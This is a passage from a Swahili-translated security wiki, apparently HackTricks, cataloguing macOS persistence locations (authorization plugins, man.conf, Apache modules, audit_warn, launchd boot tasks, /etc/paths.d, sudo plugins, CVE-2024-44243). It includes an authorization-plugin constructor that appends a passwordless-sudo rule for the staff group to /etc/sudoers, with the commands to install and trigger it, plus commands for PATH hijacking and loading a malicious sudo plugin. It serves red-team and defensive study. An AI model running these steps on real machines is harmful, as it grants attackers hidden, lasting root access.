Unaweza kuunda programu-jalizi ya uidhinishaji itakayotekelezwa mtumiaji anapoingia, ili kudumisha ufikiaji. Kwa maelezo zaidi kuhusu kuunda mojawapo ya programu-jalizi hizi, angalia makala zilizotangulia (na uwe mwangalifu: programu-jalizi iliyoandikwa vibaya inaweza kukufungia nje, na utahitaji kusafisha Mac yako kutoka kwenye hali ya urejeshaji).<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

**Hamisha** kifurushi hadi mahali kitakapopakiwa:

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

Hatimaye, ongeza **kanuni** ya kupakia programu-jalizi hii:

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

**`evaluate-mechanisms`** itaarifu mfumo wa uidhinishaji kwamba unahitaji **kuita utaratibu wa nje kwa ajili ya uidhinishaji**. Zaidi ya hayo, **`privileged`** itasababisha programu hiyo kutekelezwa na root.

Iwashe kwa:

```bash
security authorize com.asdf.asdf
```

Kisha, **kikundi cha staff kinapaswa kuwa na** ufikiaji wa sudo (soma `/etc/sudoers` ili kuthibitisha).

### Man.conf

Makala: [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- Inafaa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Lakini lazima uwe root na mtumiaji lazima atumie man
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>Mahali

- **`/private/etc/man.conf`**
  - Inahitaji root
  - **`/private/etc/man.conf`**: Kila mara man inapotumiwa

#### <span class="translation-source-anchor" id="description--exploit-3"></span>Maelezo na unyonyaji

Faili ya usanidi **`/private/etc/man.conf`** huonyesha programu-tumizi au hati itakayotumiwa kufungua faili za nyaraka za man. Kwa hiyo, njia ya faili hiyo inayotekelezeka inaweza kubadilishwa ili kila mtumiaji anapotumia man kusoma nyaraka, mlango wa nyuma utekelezwe.<sup>[[31]](#references)</sup>

Kwa mfano, weka katika **`/private/etc/man.conf`**:

```
MANPAGER /tmp/view
```

Kisha unda `/tmp/view` kama ifuatavyo:

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**Makala**: [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- Inafaa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Lakini unahitaji kuwa root na Apache inahitaji kuwa inaendeshwa
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)
  - Httpd haina ruhusa maalum

#### <span class="translation-source-anchor" id="location-35"></span>Mahali

- **`/etc/apache2/httpd.conf`**
  - Inahitaji root
  - Kichochezi: Apache2 inapoanzishwa

#### <span class="translation-source-anchor" id="description--exploit-4"></span>Maelezo na unyonyaji

Unaweza kubainisha katika `/etc/apache2/httpd.conf` kupakia moduli kwa kuongeza mstari kama huu:<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

Kwa njia hii, moduli uliyokusanya itapakiwa na Apache. Jambo pekee ni kwamba unahitaji ama **kuitia sahihi kwa cheti halali cha Apple**, au **kuongeza cheti kipya kinachoaminika** kwenye mfumo na **kuitia sahihi** nacho.

Kisha, ikihitajika, ili kuhakikisha seva inaanzishwa unaweza kutekeleza:

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Mfano wa msimbo wa Dylb:

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### <span class="translation-source-anchor" id="bsm-audit-framework"></span>Mfumo wa ukaguzi wa BSM

Maelezo: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- Inafaa kwa kukwepa sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Lakini unahitaji kuwa root, auditd iwe inaendeshwa na kusababisha onyo
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>Mahali

- **`/etc/security/audit_warn`**
  - Inahitaji root
  - **Kichochezi**: auditd inapogundua onyo

#### <span class="translation-source-anchor" id="description--exploit-5"></span>Maelezo na unyonyaji

Kila auditd inapogundua onyo, hati **`/etc/security/audit_warn`** **inatekelezwa**. Kwa hiyo unaweza kuongeza programu hasidi yako humo.<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

Unaweza kulazimisha onyo kwa `sudo audit -n`.

### <span class="translation-source-anchor" id="startup-items"></span>Vipengee vya kuanzisha

> [!CAUTION] > **Hili limepitwa na wakati, kwa hiyo hakuna chochote kinachopaswa kupatikana katika saraka hizo.**

**StartupItem** ni saraka inayopaswa kuwekwa ndani ya `/Library/StartupItems/` au `/System/Library/StartupItems/`. Mara saraka hii inapoundwa, lazima iwe na faili mbili mahususi:

1. **Hati ya rc**: Hati ya ganda inayotekelezwa wakati wa kuwasha.
2. Faili ya **plist**, inayoitwa hasa `StartupParameters.plist`, ambayo ina mipangilio mbalimbali ya usanidi.

Hakikisha kwamba hati ya rc na faili ya `StartupParameters.plist` zimewekwa ipasavyo ndani ya saraka ya **StartupItem** ili mchakato wa kuwasha uzitambue na kuzitumia.

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> Siwezi kupata kipengele hiki kwenye macOS yangu, kwa hivyo angalia makala kwa maelezo zaidi

Makala: [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Iliyotambulishwa na Apple, **emond** ni mfumo wa kurekodi kumbukumbu unaoonekana kuwa haujakamilishwa vizuri au huenda uliachwa, lakini bado unapatikana. Ingawa huduma hii isiyojulikana haina manufaa mahususi kwa msimamizi wa Mac, inaweza kutumiwa kama njia fiche ya kudumisha uwepo na watendaji tishio, na huenda isionekane na wasimamizi wengi wa macOS.<sup>[[34]](#references)</sup>

Kwa wale wanaojua kuwa ipo, kutambua matumizi yoyote hasidi ya **emond** ni rahisi. LaunchDaemon ya mfumo ya huduma hii hutafuta hati za kutekeleza katika saraka moja. Ili kukagua hili, unaweza kutumia amri ifuatayo:

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Makala: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>Mahali

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Inahitaji ruhusa za root
  - **Kichochezi**: Ukiwa na XQuartz

#### <span class="translation-source-anchor" id="description--exploit-6"></span>Maelezo na Unyonyaji

XQuartz **haisakinishwi tena kwenye macOS**, kwa hivyo ukitaka maelezo zaidi angalia makala.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="kext"></span>~~kiendelezi cha kernel~~

> [!CAUTION]
> Kusakinisha kext ni jambo gumu sana, hata ukiwa na ruhusa za root, kwa hivyo hili halichukuliwi kuwa mbinu ya kutoroka sandbox au kudumisha uwepo inayotekelezeka kwa vitendo isipokuwa uwe na unyonyaji.

#### <span class="translation-source-anchor" id="location-38"></span>Mahali

Ili kusakinisha KEXT kama kipengee cha kuwasha, inahitaji **kusakinishwa katika mojawapo ya maeneo yafuatayo**:

- `/System/Library/Extensions`
  - Faili za KEXT zilizojumuishwa ndani ya mfumo endeshi wa OS X.
- `/Library/Extensions`
  - Faili za KEXT zilizosakinishwa na programu za wahusika wengine

Unaweza kuorodhesha faili za kext zilizopakiwa kwa sasa kwa kutumia:

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

Kwa maelezo zaidi kuhusu [**viendelezi vya kernel, angalia sehemu hii**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Maelezo: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>Mahali

- **`/usr/local/bin/amstoold`**
  - Inahitaji root

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>Maelezo na unyonyaji

Inaonekana `plist` kutoka `/System/Library/LaunchAgents/com.apple.amstoold.plist` ilikuwa ikitumia programu hii huku ikitoa huduma ya XPC... jambo ni kwamba programu hiyo haikuwepo, kwa hiyo ungeweza kuweka kitu hapo na huduma ya XPC ilipoitwa, programu yako ingeendeshwa.<sup>[[35]](#references)</sup>

Siwezi tena kupata hii kwenye macOS yangu.

### ~~xsanctl~~

Maelezo: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>Mahali

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Inahitaji root
  - **Kichochezi**: Huduma inapoendeshwa (mara chache)

#### <span class="translation-source-anchor" id="description--exploit-7"></span>Maelezo na unyonyaji

Inaonekana si kawaida sana kuendesha hati hii, na hata sikuweza kuipata kwenye macOS yangu. Kwa hiyo, ikiwa unataka maelezo zaidi, angalia maelezo.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **Hii haifanyi kazi katika matoleo ya kisasa ya macOS**

Pia inawezekana kuweka hapa **amri zitakazoendeshwa wakati wa kuwasha.** Mfano wa hati ya kawaida ya rc:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>Kazi za kuwasha za launchd

Maelezo: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Husaidia kukwepa sandbox: [🔴](https://emojipedia.org/large-red-circle) (inahitaji root)
- Inahitaji root, pamoja na ama **kukwepa SIP** au ruhusa ya **`kTCCServiceSystemPolicySysAdminFiles`**/Ufikiaji Kamili wa Diski, kulingana na njia

#### <span class="translation-source-anchor" id="location-41"></span>Mahali

`launchd` hupachika plist katika sehemu yake ya **`__TEXT,__config`** , inayoelezea "kazi za kuwasha" za mapema. Hati/programu kadhaa zilizorejelewa **hazipo** kwa chaguomsingi na mshambuliaji anaweza kuziunda:

- Seti ya SIP-bypass: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- Seti ya TCC/FDA: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` ipo tayari katika Sequoia na matoleo mapya zaidi pekee)

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>Maelezo na Unyonyaji

Tupa jedwali la kazi lililopachikwa ili kuona ni faili zipi `launchd` itakazoendesha na funguo zinazotumika (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…):

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

Kuunda mojawapo ya faili zilizorejelewa (kwa mfano `/etc/rc.server`) hufanya `launchd` iendeshe faili hiyo katika kuwasha upya kunakofuata (kwa nafasi ya mtumiaji). Maingizo muhimu zaidi yanadhibitiwa na SIP au yanahitaji TCC SysAdminFiles/Full Disk Access; kwa hiyo, hii ni mbinu ya kiwango cha root inayochochewa na kuwasha upya.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Maelezo: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

Kazi ya kuwasha `rc.trampoline` huendesha **binary ya jukwaa (iliyotiwa saini na Apple)** iliyohifadhiwa kwenye kigezo cha NVRAM `apple-trusted-trampoline` wakati wa kuwasha, lakini **ikiwa tu hoja ya kuwasha `rc.trampoline=1` imewekwa na SIP imezimwa** (ikiwa na kikomo cha ukubwa cha takriban KB 390 na sharti la kutozuia utekelezaji/kurejea haraka). Kwa kuwa inahitaji **ruhusa za root + SIP kuzimwa + mzigo uliotiwa saini na Apple**, kwa vitendo haiwezekani kutumika kwa uendelevu wa mashambulizi katika ulimwengu halisi, na imeorodheshwa hapa kwa ukamilifu pekee.<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths na /etc/paths.d (utekaji wa PATH)

- Hufaa kupita sandbox: [🔴](https://emojipedia.org/large-red-circle) (unahitaji root ili kuandika)
- Root inahitajika

#### <span class="translation-source-anchor" id="location-42"></span>Mahali

- **`/etc/paths`** na **`/etc/paths.d/*`** — husomwa na **`path_helper`** (inayoitwa kutoka `/etc/zprofile`) ili kuunda `PATH` chaguomsingi wakati wa kuingia.

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>Maelezo na Unyonyaji

Vyote vinamilikiwa na root. Kuongeza saraka inayodhibitiwa na mshambuliaji mwanzoni (kwa kuhariri `/etc/paths` au kuweka faili kwenye `/etc/paths.d/`) huifanya saraka hiyo ionekane mapema katika `PATH` ya kila ganda jipya la kuingia, kwa hiyo binary hasidi yenye jina la amri ya kawaida (`ls`, `git`, …) **hufunika** ile halisi na huendeshwa wakati mwingine mwathiriwa anapoiita.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>Uepukaji wa SIP wa storagekitd (CVE-2024-44243)

Maelezo: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- Hufaa kupita sandbox: [🔴](https://emojipedia.org/large-red-circle) (unahitaji root)
- Root inahitajika; matokeo yake **hupita SIP**. macOS zilizoathiriwa ni **15.0–15.1**; imerekebishwa katika **15.2**

#### <span class="translation-source-anchor" id="location-43"></span>Mahali

- Weka kifurushi cha mfumo wa faili katika **`/Library/Filesystems/`**.

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>Maelezo na Unyonyaji

`storagekitd` ina ruhusa **`com.apple.rootless.install.heritable`** na ilianzisha jozi za programu za vifurushi vya mfumo wa faili zikiwa na uwezo huo wa kukwepa SIP **uliorithiwa**. Kwa kuweka kifurushi hasidi cha mfumo wa faili, mshambulizi angeweza kutekeleza msimbo unaokwepa SIP ili kusakinisha **viendelezi vya kernel vinavyoendelea kuwepo** au kuandika kwenye saraka za `LaunchDaemon` zinazolindwa na SIP — uendelevu unaodumu na kushinda ulinzi wa kawaida.<sup>[[46]](#references)</sup> Apple ilirekebisha tatizo hili katika macOS Sequoia 15.2.

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>Programu-jalizi za sudo (/etc/sudo.conf)

Maelezo: [Kuandika Programu-jalizi za Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Yafaa kukwepa sandbox: [🔴](https://emojipedia.org/large-red-circle) (inahitaji root ili kuandika `/etc/sudo.conf`)
- Root inahitajika ili kusakinisha; kisha programu-jalizi huendeshwa ndani ya **kila uendeshaji wa `sudo`** (katika muktadha wa setuid-root)

#### <span class="translation-source-anchor" id="location-44"></span>Mahali

- **`/etc/sudo.conf`** — Mistari ya `Plugin` hupakia vitu vya pamoja kutoka **`/usr/libexec/sudo/`** (au njia kamili). Haipo kwa chaguomsingi (sudo hutumia sera iliyojengewa ndani), kwa hiyo kuiunda ni njia safi ya kuingiza programu-jalizi.

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>Maelezo na Unyonyaji

`sudo` hupakia programu-jalizi zake za sera/idhini/ukaguzi kutoka `/etc/sudo.conf`. Kwa kuwa `sudo` ni setuid-root, programu-jalizi hasidi ya kitu cha pamoja hutekelezwa ikiwa na **haki za root kila wakati mtumiaji yeyote anapoendesha `sudo`** — uendelevu wa root wa muda mrefu ambao pia huona kila amri ya sudo.<sup>[[51]](#references)</sup> macOS husafirisha sudo 1.9.x inayotumia API ya programu-jalizi.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>Programu-jalizi za CoreMediaIO DAL

Maelezo: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Mfano mdogo: [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Mbinu ya zamani:** Imeacha kutumika tangu macOS 12.3. macOS 14.1 na matoleo ya baadaye huzima programu-jalizi za video za zamani kwa chaguomsingi. Mtumiaji lazima arejeshe usaidizi wa video za zamani kupitia Recovery kabla njia hii haijafanya kazi; kuwa na saraka inayoweza kuandikika pekee hakutoshi. [Mwongozo wa sasa wa usaidizi wa Apple](https://support.apple.com/en-us/108387).
- Root inahitajika ili kuandika kwenye saraka ya programu-jalizi. Utekelezaji wowote wa msimbo unategemea mteja tangamanifu ambaye bado hupakia programu-jalizi za DAL; hili halikujaribiwa wakati wa utekelezaji kwenye macOS 26.

#### <span class="translation-source-anchor" id="location-45"></span>Mahali

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - Root inahitajika
  - **Kichochezi:** Mteja tangamanifu wa kamera hutambua vifaa **baada ya usaidizi wa zamani kurejeshwa**. Uthibitishaji wa maktaba wa mteja unaweza kuzuia programu-jalizi ya mhusika mwingine.

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>Maelezo na Unyonyaji

Programu-jalizi za **DAL** (Tabaka la Uondoaji wa Vifaa) za CoreMediaIO zilipakiwa ndani ya mchakato na baadhi ya programu za kamera. [Uwasilishaji wa viendelezi vya kamera](https://developer.apple.com/videos/play/wwdc2022/10022/) wa Apple unasema hasa kwamba programu-jalizi za zamani za DAL **hazikufanya** kazi na FaceTime, QuickTime Player au Photo Booth, na kwamba programu nyingine nyingi hukagua uhalali wa maktaba. [Viendelezi vya kisasa vya Core Media I/O](https://developer.apple.com/documentation/coremediaio) huendeshwa nje ya mchakato, kwa kutumia modeli tofauti ya usakinishaji na idhini. Mbinu ya kihistoria ya ndani ya mchakato haimaanishi kuwa kuna njia ya jumla ya kukwepa TCC ya Kamera kwenye macOS ya sasa.<sup>[[53]](#references)[[54]](#references)</sup>

Uchunguzi wa kusoma pekee kwenye macOS 26: `/Library/CoreMediaIO/Plug-Ins/DAL` ipo na inamilikiwa na root. Usaidizi wa zamani wala upakiaji katika mteja wowote haukuthibitishwa.

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Programu-jalizi za Directory Service

Maelezo: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Utaratibu wa zamani, wenye masharti:** Inahitaji root ili kusakinisha, na programu-jalizi ambayo imesanidiwa na kupakiwa kwa hakika. API ya programu-jalizi ya DirectoryService imepitwa na wakati; chunguza usanidi wa Open Directory kwenye Mac lengwa kabla ya kuchukulia hili kama kichochezi cha kuwasha.

#### <span class="translation-source-anchor" id="location-46"></span>Mahali

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Inahitaji root
  - **Kichochezi:** `dspluginhelperd` hupakia programu-jalizi inayostahiki na kusanidiwa wakati Open Directory inapohitaji. [Mwongozo wa wakati wa utekelezaji wa programu-jalizi wa Apple](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) unasema kuwa programu-jalizi ambazo hazijasanidiwa kuanza kiotomatiki zinaweza kupakiwa kwa kuchelewa nodi yake inapofunguliwa.

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>Maelezo na unyonyaji

`dspluginhelperd` hutumia vifurushi vya zamani vya programu-jalizi za DirectoryService. Programu-jalizi hasidi inaweza kuwa njia ya utekelezaji yenye upendeleo pale programu-jalizi ya zamani inapokubaliwa na kuamilishwa; hii ni tofauti na programu-jalizi za PAM na Authorization. Kuwepo kwa saraka hakuthibitishi kwamba programu-jalizi iliyoandikwa upya itaendeshwa wakati wa kuwasha kunakofuata. Miongozo ya ndani ya Apple ya `dspluginhelperd(8)` na `opendirectoryd(8)` kwenye macOS 26.5 bado inaorodhesha helper na njia hii ya zamani.<sup>[[53]](#references)</sup>

Uchunguzi wa kusoma pekee kwenye macOS 26: `/Library/DirectoryServices/PlugIns` na `/usr/libexec/dspluginhelperd` zipo. Hakuna programu-jalizi iliyosakinishwa, kusanidiwa au kupakiwa wakati wa jaribio hili.

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>Mbinu na zana za kudumu

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [2025, mwaka wa wizi wa taarifa](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Zaidi ya LaunchAgents za kawaida - 1 - faili za uanzishaji wa shell](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Zaidi ya LaunchAgents za kawaida - 18 - X11 na XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Zaidi ya LaunchAgents za kawaida - 21 - programu zilizofunguliwa tena](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [Zaidi ya LaunchAgents za kawaida - 20 - mapendeleo ya Terminal](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Zaidi ya LaunchAgents za kawaida - 13 - programu-jalizi za sauti](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Programu-jalizi za Audio Unit (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Zaidi ya LaunchAgents za zamani - 12 - Programu-jalizi za QuickLook](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Zaidi ya LaunchAgents za zamani - 22 - LoginHook na LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Zaidi ya LaunchAgents za zamani - 4 - kazi za cron](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Zaidi ya LaunchAgents za zamani - 2 - uanzishaji wa iTerm2](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Zaidi ya LaunchAgents za zamani - 7 - programu-jalizi za xbar](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Zaidi ya LaunchAgents za zamani - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Zaidi ya LaunchAgents za zamani - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Zaidi ya LaunchAgents za zamani - 3 - Vipengee vya kuingia](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Zaidi ya LaunchAgents za zamani - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Zaidi ya LaunchAgents za zamani - 24 - Vitendo vya Folda](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Vitendo vya Folda kwa ajili ya kudumisha uwepo kwenye macOS (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Zaidi ya LaunchAgents za zamani - 27 - njia za mkato za Dock](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Zaidi ya LaunchAgents za zamani - 17 - Vichagua Rangi](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Zaidi ya LaunchAgents za zamani - 26 - Programu-jalizi za Usawazishaji wa Finder](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Kuchanganua Uendelevu wa "Mac File Opener" (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Zaidi ya LaunchAgents za zamani - 16 - Kiokoa Skrini](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Kuhifadhi Ufikiaji Wako: Vihifadhi skrini kwa ajili ya kudumisha uwepo kwenye macOS (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Zaidi ya LaunchAgents za zamani - 11 - Viingiza vya Spotlight](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Zaidi ya LaunchAgents za zamani - 9 - Kidirisha cha Mapendeleo](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Zaidi ya LaunchAgents za zamani - 19 - Hati za Kila Mara](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Zaidi ya LaunchAgents za zamani - 5 - Moduli za Uthibitishaji Zinazoweza Kuchomekwa (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Zaidi ya LaunchAgents za zamani - 28 - Programu-jalizi za Uidhinishaji](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [Wizi Endelevu wa Kitambulisho kupitia Programu-jalizi za Uidhinishaji (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Nje ya LaunchAgents za zamani nzuri - 30 - Faili ya usanidi ya man - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Nje ya LaunchAgents za zamani nzuri - 25 - Moduli za Apache2](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Nje ya LaunchAgents za zamani nzuri - 31 - Mfumo wa ukaguzi wa BSM](https://theevilbit.github.io/beyond/beyond_0031/)
